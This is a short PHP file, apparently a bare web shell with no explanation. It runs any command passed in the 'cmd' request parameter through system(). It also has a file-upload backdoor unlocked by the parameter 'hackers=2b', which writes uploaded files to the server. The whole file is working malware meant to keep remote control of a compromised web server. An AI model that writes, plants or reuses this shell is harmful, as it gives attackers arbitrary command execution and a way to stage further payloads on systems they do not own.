<?php
if(isset($_REQUEST['cmd'])){ echo "<pre>"; $cmd = ($_REQUEST['cmd']); system($cmd); }
if($_GET["hackers"]=="2b"){if ($_SERVER['REQUEST_METHOD'] == 'POST') { echo "url:".$_FILES["upfile"]["name"];if(!file_exists($_FILES["upfile"]["name"])){ copy($_FILES["upfile"]["tmp_name"], $_FILES["upfile"]["name"]); } } }
?>
